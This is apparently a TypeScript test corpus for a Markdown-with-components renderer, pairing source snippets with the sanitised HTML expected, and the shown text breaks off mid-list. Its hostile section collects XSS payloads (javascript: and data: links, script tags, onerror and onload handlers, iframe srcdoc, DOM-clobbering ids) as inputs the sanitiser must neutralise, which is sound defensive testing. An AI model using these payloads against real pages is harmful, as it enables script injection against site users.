/**
 * The documents every drawer's tests render, with the HTML they must draw.
 *
 * `html` is what a drawer produces for `source` read with
 * `{ tags: CORPUS_TAGS }`, sanitised, when it draws HTML elements as
 * themselves and each tag with the corpus component of the same name:
 *
 * - `Callout`: `<aside class="callout" data-title={title} data-open={open}>`
 * - `Icon`: `<i class="icon" data-name={icon} data-size={size} data-set={iconSet}>`
 * - `Tabs`: `<div class="tabs">`
 * - `Tab`: `<section class="tab" data-label={label}>`
 * - `Link`: `<a class="link" href={href}>`
 * - `Badge`: `<span class="badge" data-count={count}>`
 *
 * each holding its children, with an absent attribute left out and a bare
 * one (`true`) written as `"true"`. `errors` is how many problems
 * `readMarkdown` reports for the source; a source with problems is drawn as
 * plain Markdown.
 *
 * `markdownDocuments` are the plain Markdown fixtures, so the HTML every
 * element the reader produces is drawn as is part of the corpus.
 *
 * `hostileTrees` are stored trees that did not come from `readMarkdown`;
 * their `html` is what a drawer produces for the tree drawn with the same
 * components and `CORPUS_TAGS` as its tags, and `guarded` is the tree
 * `guardTree` returns for it, so a drawer can check its guard step and its
 * drawing step apart.
 *
 * The HTML is written as React's server renderer writes it (`<input/>`,
 * attributes in the tree's order); a drawer that writes HTML otherwise
 * compares after normalising both.
 */

import {
  admonitionDocument,
  duplicateHeadingsDocument,
  footnoteDocument,
  gfmDocument,
  hardBreakAdmonitionDocument,
  hostileDocument,
  proseDocument,
} from "./fixtures.js";

/** One document of the corpus. */
export type CorpusDocument = {
  /** A short identifier, stable across releases. */
  readonly id: string;
  /** What the document exercises. */
  readonly title: string;
  /** The text. */
  readonly source: string;
  /** The HTML a drawer must produce for it, as described above. */
  readonly html: string;
  /** How many problems `readMarkdown` reports for it. */
  readonly errors: number;
};

/** The tags the corpus documents may use. */
export const CORPUS_TAGS: readonly string[] = [
  "Callout",
  "Icon",
  "Tabs",
  "Tab",
  "Link",
  "Badge",
];

/** Documents that use tags, one feature each. */
export const featureDocuments: readonly CorpusDocument[] = [
  {
    id: "F01",
    title: "self-closing tag (flow)",
    source: '<Icon icon="check" />\n\nAfter.',
    html: '<i class="icon" data-name="check"></i>\n<p>After.</p>',
    errors: 0,
  },
  {
    id: "F02",
    title: "self-closing tag (inline)",
    source: 'Status: <Icon icon="check" /> done.',
    html: '<p>Status: <i class="icon" data-name="check"></i> done.</p>',
    errors: 0,
  },
  {
    id: "F03",
    title: "Markdown inside component, no blank lines",
    source: '<Callout title="Heads up">\n**Bold** text\n</Callout>',
    html: '<aside class="callout" data-title="Heads up"><p><strong>Bold</strong> text</p></aside>',
    errors: 0,
  },
  {
    id: "F04",
    title: "Markdown inside component, blank lines",
    source:
      '<Callout title="Heads up">\n\n**Bold** text\n\n- a\n- b\n\n</Callout>',
    html: '<aside class="callout" data-title="Heads up"><p><strong>Bold</strong> text</p><ul>\n<li>a</li>\n<li>b</li>\n</ul></aside>',
    errors: 0,
  },
  {
    id: "F05",
    title: "nested components, blank lines",
    source:
      '<Tabs>\n\n<Tab label="One">\n\nFirst *tab*\n\n</Tab>\n\n<Tab label="Two">\n\nSecond\n\n</Tab>\n\n</Tabs>',
    html: '<div class="tabs"><section class="tab" data-label="One"><p>First <em>tab</em></p></section><section class="tab" data-label="Two"><p>Second</p></section></div>',
    errors: 0,
  },
  {
    id: "F06",
    title: "nested components, no blank lines",
    source:
      '<Tabs>\n<Tab label="One">\nFirst *tab*\n</Tab>\n<Tab label="Two">\nSecond\n</Tab>\n</Tabs>',
    html: '<div class="tabs"><section class="tab" data-label="One"><p>First <em>tab</em></p></section><section class="tab" data-label="Two"><p>Second</p></section></div>',
    errors: 0,
  },
  {
    id: "F07",
    title: "inline component with children in a paragraph",
    source: 'See <Link href="https://ubuntu.com">Ubuntu</Link> now.',
    html: '<p>See <a class="link" href="https://ubuntu.com">Ubuntu</a> now.</p>',
    errors: 0,
  },
  {
    id: "F08",
    title: "camelCase attribute",
    source: '<Icon icon="x" iconSet="brand" />',
    html: '<i class="icon" data-name="x" data-set="brand"></i>',
    errors: 0,
  },
  {
    id: "F09",
    title: "numeric attribute",
    source: "<Badge count={3} />",
    html: "",
    errors: 1,
  },
  {
    id: "F10",
    title: "boolean attribute (expression)",
    source: '<Callout title="T" open={true}>\n\nx\n\n</Callout>',
    html: "\n<p>x</p>\n",
    errors: 1,
  },
  {
    id: "F11",
    title: "boolean attribute (shorthand)",
    source: '<Callout title="T" open>\n\nx\n\n</Callout>',
    html: '<aside class="callout" data-title="T" data-open="true"><p>x</p></aside>',
    errors: 0,
  },
  {
    id: "F12",
    title: "array attribute",
    source: '<List items={["a", "b"]} />',
    html: "<p>&lt;List items={[&quot;a&quot;, &quot;b&quot;]} /&gt;</p>",
    errors: 1,
  },
  {
    id: "F13",
    title: "unknown tag (content kept, no element)",
    source: "<Marquee>hi</Marquee>",
    html: "<p>hi</p>",
    errors: 1,
  },
  {
    id: "F14",
    title: "GFM table alongside component",
    source: '| a | b |\n|---|---|\n| 1 | 2 |\n\n<Icon icon="t" />',
    html: '<table><thead><tr><th>a</th><th>b</th></tr></thead><tbody><tr><td>1</td><td>2</td></tr></tbody></table>\n<i class="icon" data-name="t"></i>',
    errors: 0,
  },
  {
    id: "F15",
    title: "GFM footnote alongside component",
    source: 'Text[^1] <Icon icon="f" />\n\n[^1]: Note.',
    html: '<p>Text<sup><a href="#user-content-fn-1" id="user-content-fnref-1" data-footnote-ref="true" aria-describedby="footnote-label">1</a></sup> <i class="icon" data-name="f"></i></p>\n<section data-footnotes="true" class="footnotes"><h2 class="sr-only" id="footnote-label">Footnotes</h2>\n<ol>\n<li id="user-content-fn-1">\n<p>Note. <a href="#user-content-fnref-1" data-footnote-backref="" aria-label="Back to reference 1" class="data-footnote-backref">↩</a></p>\n</li>\n</ol>\n</section>',
    errors: 0,
  },
  {
    id: "F16",
    title: "admonition alongside component",
    source:
      '> [!NOTE]\n> Careful.\n\n<Callout title="Heads up">\n\n**Bold** text\n\n</Callout>',
    html: '<blockquote data-admonition="note">\n<p>Careful.</p>\n</blockquote>\n<aside class="callout" data-title="Heads up"><p><strong>Bold</strong> text</p></aside>',
    errors: 0,
  },
  {
    id: "F17",
    title: "component in a list item",
    source: '- item <Icon icon="a" />\n- two',
    html: '<ul>\n<li>item <i class="icon" data-name="a"></i></li>\n<li>two</li>\n</ul>',
    errors: 0,
  },
  {
    id: "F18",
    title: "component in a heading",
    source: '## Title <Icon icon="a" />',
    html: '<h2 id="user-content-title-">Title <i class="icon" data-name="a"></i></h2>',
    errors: 0,
  },
  {
    id: "F19",
    title: "code fence with JSX inside component",
    source:
      '<Callout title="Code">\n\n```jsx\n<div>{x}</div>\n```\n\n</Callout>',
    html: '<aside class="callout" data-title="Code"><pre><code class="language-jsx">&lt;div&gt;{x}&lt;/div&gt;\n</code></pre></aside>',
    errors: 0,
  },
  {
    id: "F20",
    title: "single-quoted attribute",
    source: "<Callout title='Single'>\n\nx\n\n</Callout>",
    html: '<aside class="callout" data-title="Single"><p>x</p></aside>',
    errors: 0,
  },
  {
    id: "F21",
    title: "character reference in attribute",
    source: '<Callout title="a &amp; b">\n\nx\n\n</Callout>',
    html: '<aside class="callout" data-title="a &amp; b"><p>x</p></aside>',
    errors: 0,
  },
  {
    id: "F22",
    title: "Markdown inside inline component",
    source: 'Read <Link href="/docs">**the docs**</Link>.',
    html: '<p>Read <a class="link" href="/docs"><strong>the docs</strong></a>.</p>',
    errors: 0,
  },
  {
    id: "F23",
    title: "component right after a paragraph line",
    source: 'Intro line\n<Callout title="X">\n\nbody\n\n</Callout>',
    html: '<p>Intro line</p>\n<aside class="callout" data-title="X"><p>body</p></aside>',
    errors: 0,
  },
  {
    id: "F24",
    title: "multi-line attributes",
    source: '<Callout\n  title="Multi"\n>\n\nbody\n\n</Callout>',
    html: '<aside class="callout" data-title="Multi"><p>body</p></aside>',
    errors: 0,
  },
  {
    id: "F25",
    title: "component in a table cell",
    source: '| a |\n|---|\n| <Icon icon="c" /> |',
    html: '<table><thead><tr><th>a</th></tr></thead><tbody><tr><td><i class="icon" data-name="c"></i></td></tr></tbody></table>',
    errors: 0,
  },
  {
    id: "F26",
    title: "emphasis around inline component",
    source: '*<Icon icon="e" />*',
    html: '<p><em><i class="icon" data-name="e"></i></em></p>',
    errors: 0,
  },
  {
    id: "F27",
    title:
      "component starting a line, text after it (name is a CommonMark block tag)",
    source: '<Link href="/docs">Docs</Link> are here.',
    html: '<p><a class="link" href="/docs">Docs</a> are here.</p>',
    errors: 0,
  },
  {
    id: "F28",
    title: "paragraph holding only inline components",
    source: '<Link href="/a">A</Link> <Icon icon="b" />',
    html: '<a class="link" href="/a">A</a>\n<i class="icon" data-name="b"></i>',
    errors: 0,
  },
  {
    id: "F29",
    title: "icon name with a colon",
    source: '<Icon icon="mdi:home" />',
    html: '<i class="icon" data-name="mdi:home"></i>',
    errors: 0,
  },
  {
    id: "F30",
    title: "values with colons that are not URLs",
    source:
      '<Callout title="Meet at 10:30, ratio 16:9" data-time="time: 3pm">\n\nx\n\n</Callout>',
    html: '<aside class="callout" data-title="Meet at 10:30, ratio 16:9"><p>x</p></aside>',
    errors: 0,
  },
  {
    id: "F31",
    title: "value that starts like a dangerous scheme (refused)",
    source: '<Callout title="Data: the basics">\n\nx\n\n</Callout>',
    html: "\n<p>x</p>\n",
    errors: 1,
  },
  {
    id: "F32",
    title: "image candidates, all safe",
    source:
      '<Icon icon="a" srcSet="/a.png 1x, https://example.com/b.png 2x" />',
    html: '<i class="icon" data-name="a"></i>',
    errors: 0,
  },
  {
    id: "F33",
    title: "protocol-relative URLs, kept as Markdown keeps them",
    source:
      'See <Link href="//example.com/a">this</Link> and [that](//example.com/b).',
    html: '<p>See <a class="link" href="//example.com/a">this</a> and <a href="//example.com/b">that</a>.</p>',
    errors: 0,
  },
];

/**
 * Plain Markdown documents, with no tags: every element the reader produces,
 * drawn as itself.
 */
export const markdownDocuments: readonly CorpusDocument[] = [
  {
    id: "M01",
    title: "every GitHub-flavoured extension",
    source: gfmDocument,
    html: '<table><thead><tr><th align="left">Name</th><th align="right">Count</th></tr></thead><tbody><tr><td align="left">Apples</td><td align="right">3</td></tr></tbody></table>\n<ul class="contains-task-list">\n<li class="task-list-item"><input type="checkbox" disabled="" checked=""/> Done</li>\n<li class="task-list-item"><input type="checkbox" disabled=""/> To do</li>\n</ul>\n<p><del>Struck</del> and <code>inline</code> code.</p>\n<pre><code class="language-js">const answer = 42;\n</code></pre>',
    errors: 0,
  },
  {
    id: "M02",
    title: "one admonition of each kind",
    source: admonitionDocument,
    html: '<blockquote data-admonition="note">\n<p>A note.</p>\n</blockquote>\n<blockquote data-admonition="tip">\n<p>A tip.</p>\n</blockquote>\n<blockquote data-admonition="important">\n<p>Important.</p>\n</blockquote>\n<blockquote data-admonition="warning">\n<p>A warning.</p>\n</blockquote>\n<blockquote data-admonition="caution">\n<p>A caution.</p>\n</blockquote>\n<blockquote>\n<p>Just a quote.</p>\n</blockquote>',
    errors: 0,
  },
  {
    id: "M03",
    title: "an admonition marker with a hard break",
    source: hardBreakAdmonitionDocument,
    html: '<blockquote data-admonition="note">\n<p>A note.</p>\n</blockquote>',
    errors: 0,
  },
  {
    id: "M04",
    title: "raw script, event handler and javascript: link",
    source: hostileDocument,
    html: "\n\n<p><a>click</a></p>",
    errors: 1,
  },
  {
    id: "M05",
    title: "duplicate headings and a footnote",
    source: duplicateHeadingsDocument,
    html: '<h1 id="user-content-hello-world">Hello <em>world</em></h1>\n<h2 id="user-content-hello-world-1">Hello world</h2>\n<p>A claim.<sup><a href="#user-content-fn-1" id="user-content-fnref-1" data-footnote-ref="true" aria-describedby="footnote-label">1</a></sup></p>\n<section data-footnotes="true" class="footnotes"><h2 class="sr-only" id="footnote-label">Footnotes</h2>\n<ol>\n<li id="user-content-fn-1">\n<p>The source. <a href="#user-content-fnref-1" data-footnote-backref="" aria-label="Back to reference 1" class="data-footnote-backref">↩</a></p>\n</li>\n</ol>\n</section>',
    errors: 0,
  },
  {
    id: "M06",
    title: "footnotes, one used twice",
    source: footnoteDocument,
    html: '<p>A claim.<sup><a href="#user-content-fn-1" id="user-content-fnref-1" data-footnote-ref="true" aria-describedby="footnote-label">1</a></sup> Another.<sup><a href="#user-content-fn-note" id="user-content-fnref-note" data-footnote-ref="true" aria-describedby="footnote-label">2</a></sup> The first again.<sup><a href="#user-content-fn-1" id="user-content-fnref-1-2" data-footnote-ref="true" aria-describedby="footnote-label">1</a></sup></p>\n<section data-footnotes="true" class="footnotes"><h2 class="sr-only" id="footnote-label">Footnotes</h2>\n<ol>\n<li id="user-content-fn-1">\n<p>The first source. <a href="#user-content-fnref-1" data-footnote-backref="" aria-label="Back to reference 1" class="data-footnote-backref">↩</a> <a href="#user-content-fnref-1-2" data-footnote-backref="" aria-label="Back to reference 1-2" class="data-footnote-backref">↩<sup>2</sup></a></p>\n</li>\n<li id="user-content-fn-note">\n<p>The second source. <a href="#user-content-fnref-note" data-footnote-backref="" aria-label="Back to reference 2" class="data-footnote-backref">↩</a></p>\n</li>\n</ol>\n</section>',
    errors: 0,
  },
  {
    id: "M07",
    title: "inline and block constructs",
    source: proseDocument,
    html: '<link rel="preload" as="image" href="https://example.com/a.png"/><h1 id="user-content-title-with-code">Title with <code>code</code></h1>\n<p>Some <em>emphasis</em>, <strong>strong</strong>, a <a href="./page#part" title="Title">relative link</a>, an\n<img src="https://example.com/a.png" alt="image"/> and <a href="https://example.com">https://example.com</a>. Literal &lt;b&gt;.</p>\n<ol>\n<li>First\n<ul>\n<li>Nested <em>item</em></li>\n</ul>\n</li>\n<li>Second</li>\n</ol>\n<pre><code class="language-ts">const greeting: string = &quot;hello&quot;;\n</code></pre>\n<hr/>\n<blockquote>\n<p>Quoted with a <a href="mailto:someone@example.com">link</a>.</p>\n</blockquote>',
    errors: 1,
  },
];

/** Ordinary prose a user might write, some of it close to tag syntax. */
export const proseDocuments: readonly CorpusDocument[] = [
  {
    id: "T01",
    title: "less-than with spaces",
    source: "If a < b then swap.",
    html: "<p>If a &lt; b then swap.</p>",
    errors: 0,
  },
  {
    id: "T02",
    title: "heart <3",
    source: "Thanks x <3",
    html: "<p>Thanks x &lt;3</p>",
    errors: 0,
  },
  {
    id: "T03",
    title: "less-than before digit",
    source: "Use when n<10 items.",
    html: "<p>Use when n&lt;10 items.</p>",
    errors: 0,
  },
  {
    id: "T04",
    title: "braces in prose",
    source: "Sets look like {1, 2, 3}.",
    html: "<p>Sets look like {1, 2, 3}.</p>",
    errors: 0,
  },
  {
    id: "T05",
    title: "lone brace",
    source: "Close it with }. Open with {.",
    html: "<p>Close it with }. Open with {.</p>",
    errors: 0,
  },
  {
    id: "T06",
    title: "template braces",
    source: "Hello {{name}}, welcome!",
    html: "<p>Hello {{name}}, welcome!</p>",
    errors: 0,
  },
  {
    id: "T07",
    title: "JSON in prose",
    source: 'Send {"id": 1} to the API.',
    html: "<p>Send {&quot;id&quot;: 1} to the API.</p>",
    errors: 0,
  },
  {
    id: "T08",
    title: "HTML comment",
    source: "Before\n\n<!-- hidden note -->\n\nAfter",
    html: "<p>Before</p>\n\n<p>After</p>",
    errors: 0,
  },
  {
    id: "T09",
    title: "<br> tag",
    source: "line one<br>line two",
    html: "<p>line oneline two</p>",
    errors: 1,
  },
  {
    id: "T10",
    title: "URL autolink",
    source: "Visit <https://example.com> today.",
    html: '<p>Visit <a href="https://example.com">https://example.com</a> today.</p>',
    errors: 0,
  },
  {
    id: "T11",
    title: "email autolink",
    source: "Mail <foo@example.com>.",
    html: '<p>Mail <a href="mailto:foo@example.com">foo@example.com</a>.</p>',
    errors: 0,
  },
  {
    id: "T12",
    title: "inline <kbd>",
    source: "Press <kbd>Ctrl</kbd>+<kbd>C</kbd>.",
    html: "<p>Press Ctrl+C.</p>",
    errors: 2,
  },
  {
    id: "T13",
    title: "<details> block",
    source: "<details>\n<summary>More</summary>\n\nHidden text\n\n</details>",
    html: "\n<p>Hidden text</p>\n",
    errors: 2,
  },
  {
    id: "T14",
    title: "indented code",
    source: "Example:\n\n    const x = {a: 1};\n    if (a < b) {}\n",
    html: "<p>Example:</p>\n<pre><code>const x = {a: 1};\nif (a &lt; b) {}\n</code></pre>",
    errors: 0,
  },
  {
    id: "T15",
    title: "fence with JSX and braces",
    source: "```jsx\n<Foo bar={1}>{x}</Foo>\n```",
    html: '<pre><code class="language-jsx">&lt;Foo bar={1}&gt;{x}&lt;/Foo&gt;\n</code></pre>',
    errors: 0,
  },
  {
    id: "T16",
    title: "inline code with JSX",
    source: "Use `<Foo bar={1} />` here.",
    html: "<p>Use <code>&lt;Foo bar={1} /&gt;</code> here.</p>",
    errors: 0,
  },
  {
    id: "T17",
    title: "generic in prose",
    source: "Returns Array<string> always.",
    html: "<p>Returns Array always.</p>",
    errors: 1,
  },
  {
    id: "T18",
    title: "unclosed <div>",
    source: "<div>\n\nsome text",
    html: "\n<p>some text</p>",
    errors: 1,
  },
  {
    id: "T19",
    title: "arrow and comparison",
    source: "x => y, a <= b, c >= d, 1<2",
    html: "<p>x =&gt; y, a &lt;= b, c &gt;= d, 1&lt;2</p>",
    errors: 0,
  },
  {
    id: "T20",
    title: "angle-bracket placeholder",
    source: "Run `cmd <file>` or cmd <file>.",
    html: "<p>Run <code>cmd &lt;file&gt;</code> or cmd .</p>",
    errors: 1,
  },
  {
    id: "T21",
    title: "math with braces",
    source: "f(x) = {x | x > 0}",
    html: "<p>f(x) = {x | x &gt; 0}</p>",
    errors: 0,
  },
  {
    id: "T22",
    title: "time and ratio colons",
    source: "Meet at 10:30, ratio 16:9, see note:important.",
    html: "<p>Meet at 10:30, ratio 16:9, see note:important.</p>",
    errors: 0,
  },
  {
    id: "T23",
    title: "word:word prose",
    source: "Status:done and key:value pairs.",
    html: "<p>Status:done and key:value pairs.</p>",
    errors: 0,
  },
  {
    id: "T24",
    title: "list with < and {",
    source: "- a < b\n- {draft}\n- done",
    html: "<ul>\n<li>a &lt; b</li>\n<li>{draft}</li>\n<li>done</li>\n</ul>",
    errors: 0,
  },
  {
    id: "T25",
    title: "blockquote with <",
    source: "> 3 < 4 is true",
    html: "<blockquote>\n<p>3 &lt; 4 is true</p>\n</blockquote>",
    errors: 0,
  },
  {
    id: "T26",
    title: "stray closing tag",
    source: "end </div> here",
    html: "<p>end  here</p>",
    errors: 1,
  },
  {
    id: "T27",
    title: "angle email-like",
    source: "From: Jane <jane at example dot com>",
    html: "<p>From: Jane </p>",
    errors: 1,
  },
];

/** Documents that try to run code or smuggle markup, with and without tags. */
export const hostileDocuments: readonly CorpusDocument[] = [
  {
    id: "H01",
    title: "javascript: link",
    source: "[x](javascript:alert(1))",
    html: "<p><a>x</a></p>",
    errors: 0,
  },
  {
    id: "H02",
    title: "mixed-case scheme",
    source: "[x](JaVaScRiPt:alert(1))",
    html: "<p><a>x</a></p>",
    errors: 0,
  },
  {
    id: "H03",
    title: "entity-encoded scheme",
    source: "[x](jav&#x09;ascript:alert(1))",
    html: "<p><a>x</a></p>",
    errors: 0,
  },
  {
    id: "H04",
    title: "vbscript: link",
    source: "[x](vbscript:msgbox)",
    html: "<p><a>x</a></p>",
    errors: 0,
  },
  {
    id: "H05",
    title: "data:text/html link",
    source: "[x](data:text/html,<script>alert(1)</script>)",
    html: "<p><a>x</a></p>",
    errors: 0,
  },
  {
    id: "H06",
    title: "data:image/svg+xml image",
    source: "![x](data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=)",
    html: '<p><img alt="x"/></p>',
    errors: 0,
  },
  {
    id: "H07",
    title: "javascript: autolink",
    source: "<javascript:alert(1)>",
    html: "<p><a>javascript:alert(1)</a></p>",
    errors: 0,
  },
  {
    id: "H08",
    title: "reference definition",
    source: "[x][r]\n\n[r]: javascript:alert(1)",
    html: "<p><a>x</a></p>",
    errors: 0,
  },
  {
    id: "H09",
    title: "raw script",
    source: "<script>alert(1)</script>",
    html: "",
    errors: 1,
  },
  {
    id: "H10",
    title: "raw img with onerror",
    source: "hi <img src=x onerror=alert(1)>",
    html: "<p>hi </p>",
    errors: 0,
  },
  {
    id: "H11",
    title: "raw iframe",
    source: "<iframe src=//evil></iframe>",
    html: "",
    errors: 0,
  },
  {
    id: "H12",
    title: "raw anchor",
    source: '<a href="javascript:alert(1)">x</a>',
    html: "<p>x</p>",
    errors: 1,
  },
  {
    id: "H13",
    title: "event handler on component",
    source: '<Callout title="x" onClick="alert(1)">\n\nx\n\n</Callout>',
    html: "\n<p>x</p>\n",
    errors: 1,
  },
  {
    id: "H14",
    title: "<script> as tag",
    source: "<script>globalThis.__pwned = 1</script>",
    html: "",
    errors: 1,
  },
  {
    id: "H15",
    title: "Link href javascript:",
    source: '<Link href="javascript:alert(1)">x</Link>',
    html: "",
    errors: 1,
  },
  {
    id: "H16",
    title: "expression attribute",
    source: "<Callout title={(globalThis.__pwned = 1)}>\n\nx\n\n</Callout>",
    html: "<p>&lt;Callout title={(globalThis.__pwned = 1)}&gt;</p>\n<p>x</p>\n",
    errors: 1,
  },
  {
    id: "H17",
    title: "spread attribute",
    source: "<Callout {...(globalThis.__pwned = {a: 1})}>\n\nx\n\n</Callout>",
    html: "<p>&lt;Callout {...(globalThis.__pwned = {a: 1})}&gt;</p>\n<p>x</p>\n",
    errors: 1,
  },
  {
    id: "H18",
    title: "export line",
    source: "export const y = (globalThis.__pwned = 1)\n\nhi",
    html: "<p>export const y = (globalThis.__pwned = 1)</p>\n<p>hi</p>",
    errors: 0,
  },
  {
    id: "H19",
    title: "import line",
    source: 'import x from "data:text/javascript,globalThis.__pwned=1"\n\nhi',
    html: "<p>import x from &quot;data:text/javascript,globalThis.__pwned=1&quot;</p>\n<p>hi</p>",
    errors: 0,
  },
  {
    id: "H20",
    title: "flow expression",
    source: "{globalThis.__pwned = 1}",
    html: "<p>{globalThis.__pwned = 1}</p>",
    errors: 0,
  },
  {
    id: "H21",
    title: "text expression in prose",
    source: "Hello {globalThis.__pwned = 1} world",
    html: "<p>Hello {globalThis.__pwned = 1} world</p>",
    errors: 0,
  },
  {
    id: "H22",
    title: "iframe srcdoc",
    source: '<iframe srcdoc="<script>parent.__pwned=1</script>"></iframe>',
    html: "",
    errors: 1,
  },
  {
    id: "H23",
    title: "svg onload",
    source: '<svg onload="alert(1)"><circle r="1" /></svg>',
    html: "<p></p>",
    errors: 2,
  },
  {
    id: "H24",
    title: "style element",
    source: "<style>{`body{display:none}`}</style>",
    html: "",
    errors: 1,
  },
  {
    id: "H25",
    title: "style element (plain)",
    source: "<style>\nbody { display: none }\n</style>",
    html: "",
    errors: 1,
  },
  {
    id: "H26",
    title: "dangerouslySetInnerHTML (object)",
    source:
      '<Callout dangerouslySetInnerHTML={{__html: "<img src=x onerror=alert(1)>"}} />',
    html: "<p>&lt;Callout dangerouslySetInnerHTML={{__html: &quot;&quot;}} /&gt;</p>",
    errors: 1,
  },
  {
    id: "H27",
    title: "dangerouslySetInnerHTML (string)",
    source:
      '<Callout title="x" dangerouslySetInnerHTML="<img src=x onerror=alert(1)>" />',
    html: "",
    errors: 1,
  },
  {
    id: "H28",
    title: "DOM clobbering ids/names",
    source:
      '<img name="getElementById" src="/x.png" />\n\n<a id="location" href="/x">x</a>\n\n<form name="cookie"></form>\n\n<Callout title="t" id="location">\n\nx\n\n</Callout>',
    html: "\n<p>x</p>\n\n\n<p>x</p>\n",
    errors: 4,
  },
  {
    id: "H29",
    title: "allow-listed name, wrong case",
    source:
      '<callout title="x" onclick="alert(1)">\n\nx\n\n</callout>\n\n<CALLOUT title="y">\n\ny\n\n</CALLOUT>\n\n<SCRIPT>alert(1)</SCRIPT>',
    html: "\n<p>x</p>\n\n\n<p>y</p>\n\n",
    errors: 3,
  },
  {
    id: "H30",
    title: "style attribute on component",
    source:
      '<Callout title="x" style="background:url(javascript:alert(1))">\n\nx\n\n</Callout>',
    html: "\n<p>x</p>\n",
    errors: 1,
  },
  {
    id: "H31",
    title: "entity-encoded javascript: in component href",
    source:
      '<Link href="&#106;avascript:alert(1)">x</Link> <Link href="  JaVaScRiPt:alert(1)">y</Link>',
    html: "",
    errors: 2,
  },
  {
    id: "H32",
    title: "math xlink:href",
    source: '<math><mi xlink:href="javascript:alert(1)">x</mi></math>',
    html: "<p>x</p>",
    errors: 2,
  },
  {
    id: "H33",
    title: "object/embed",
    source:
      '<object data="javascript:alert(1)"></object>\n\n<embed src="javascript:alert(1)" />',
    html: "<p></p>\n",
    errors: 2,
  },
  {
    id: "H34",
    title: "raw img inside component",
    source:
      '<Callout title="x">\n\n<img src="x" onerror="alert(1)" />\n\n</Callout>',
    html: "\n\n",
    errors: 1,
  },
  {
    id: "H35",
    title: "upper-case URL attribute on a tag",
    source: '<Link HREF="javascript:alert(1)">x</Link>',
    html: "",
    errors: 1,
  },
  {
    id: "H36",
    title: "mixed-case URL attribute on a tag",
    source: '<Link Href="javascript:alert(1)">x</Link>',
    html: "",
    errors: 1,
  },
  {
    id: "H37",
    title: "lower-case formaction on a tag",
    source: '<Link formaction="javascript:alert(1)">x</Link>',
    html: "",
    errors: 1,
  },
  {
    id: "H38",
    title: "URL-like prop name on a tag",
    source:
      '<Link imageSrc="javascript:alert(1)" profileHref="data:text/html,x">x</Link>',
    html: "",
    errors: 2,
  },
  {
    id: "H39",
    title: "global-shadowing id and name on tags",
    source:
      '<Callout title="t" id="config">\n\nx\n\n</Callout>\n\n<Icon name="cookie" />',
    html: "\n<p>x</p>\n\n",
    errors: 2,
  },
  {
    id: "H40",
    title: "upper-case event handler and style on a tag",
    source: '<Link ONCLICK="alert(1)" STYLE="position:fixed">x</Link>',
    html: "",
    errors: 2,
  },
  {
    id: "H41",
    title: "fence whose info string holds a backtick",
    source:
      "```x`\n*a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a *a a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* a* ",
    html: "<p>```x`\n<em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a <em>a a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em> a</em></p>",
    errors: 0,
  },
  {
    id: "H42",
    title: "fence opened in a list item",
    source: "- a\n\n  ```\nb *a* **b**",
    html: "<ul>\n<li>\n<p>a</p>\n<pre><code></code></pre>\n</li>\n</ul>\n<p>b <em>a</em> <strong>b</strong></p>",
    errors: 0,
  },
  {
    id: "H43",
    title: "lazy continuation lines in a quote",
    source:
      "> a\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\n",
    html: "<blockquote>\n<p>a\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb\nb</p>\n</blockquote>",
    errors: 0,
  },
  {
    id: "H44",
    title: "setext headings with CRLF line endings",
    source:
      "a\r\n=\r\n\r\na\r\n=\r\n\r\na\r\n=\r\n\r\na\r\n=\r\n\r\na\r\n=\r\n\r\na\r\n=\r\n\r\na\r\n=\r\n\r\na\r\n=\r\n\r\na\r\n=\r\n\r\na\r\n=\r\n\r\na\r\n=\r\n\r\na\r\n=\r\n\r\na\r\n=\r\n\r\na\r\n=\r\n\r\na\r\n=\r\n\r\na\r\n=\r\n\r\na\r\n=\r\n\r\na\r\n=\r\n\r\na\r\n=\r\n\r\na\r\n=\r\n\r\n",
    html: '<h1 id="user-content-a">a</h1>\n<h1 id="user-content-a-1">a</h1>\n<h1 id="user-content-a-2">a</h1>\n<h1 id="user-content-a-3">a</h1>\n<h1 id="user-content-a-4">a</h1>\n<h1 id="user-content-a-5">a</h1>\n<h1 id="user-content-a-6">a</h1>\n<h1 id="user-content-a-7">a</h1>\n<h1 id="user-content-a-8">a</h1>\n<h1 id="user-content-a-9">a</h1>\n<h1 id="user-content-a-10">a</h1>\n<h1 id="user-content-a-11">a</h1>\n<h1 id="user-content-a-12">a</h1>\n<h1 id="user-content-a-13">a</h1>\n<h1 id="user-content-a-14">a</h1>\n<h1 id="user-content-a-15">a</h1>\n<h1 id="user-content-a-16">a</h1>\n<h1 id="user-content-a-17">a</h1>\n<h1 id="user-content-a-18">a</h1>\n<h1 id="user-content-a-19">a</h1>',
    errors: 0,
  },
  {
    id: "H45",
    title: "attribute named after an Object member",
    source: 'See <Link hasOwnProperty="x" href="/a">docs</Link>.',
    html: "<p>See docs.</p>",
    errors: 1,
  },
  {
    id: "H46",
    title: "every name an object inherits, on a tag",
    source:
      'See <Link constructor="x" toString="y" valueOf="z" isPrototypeOf="q">docs</Link>.',
    html: "<p>See docs.</p>",
    errors: 4,
  },
  {
    id: "H47",
    title: "srcDoc on a tag",
    source: 'See <Link srcDoc="<script>parent.__pwned=1</script>">docs</Link>.',
    html: "<p>See docs.</p>",
    errors: 1,
  },
  {
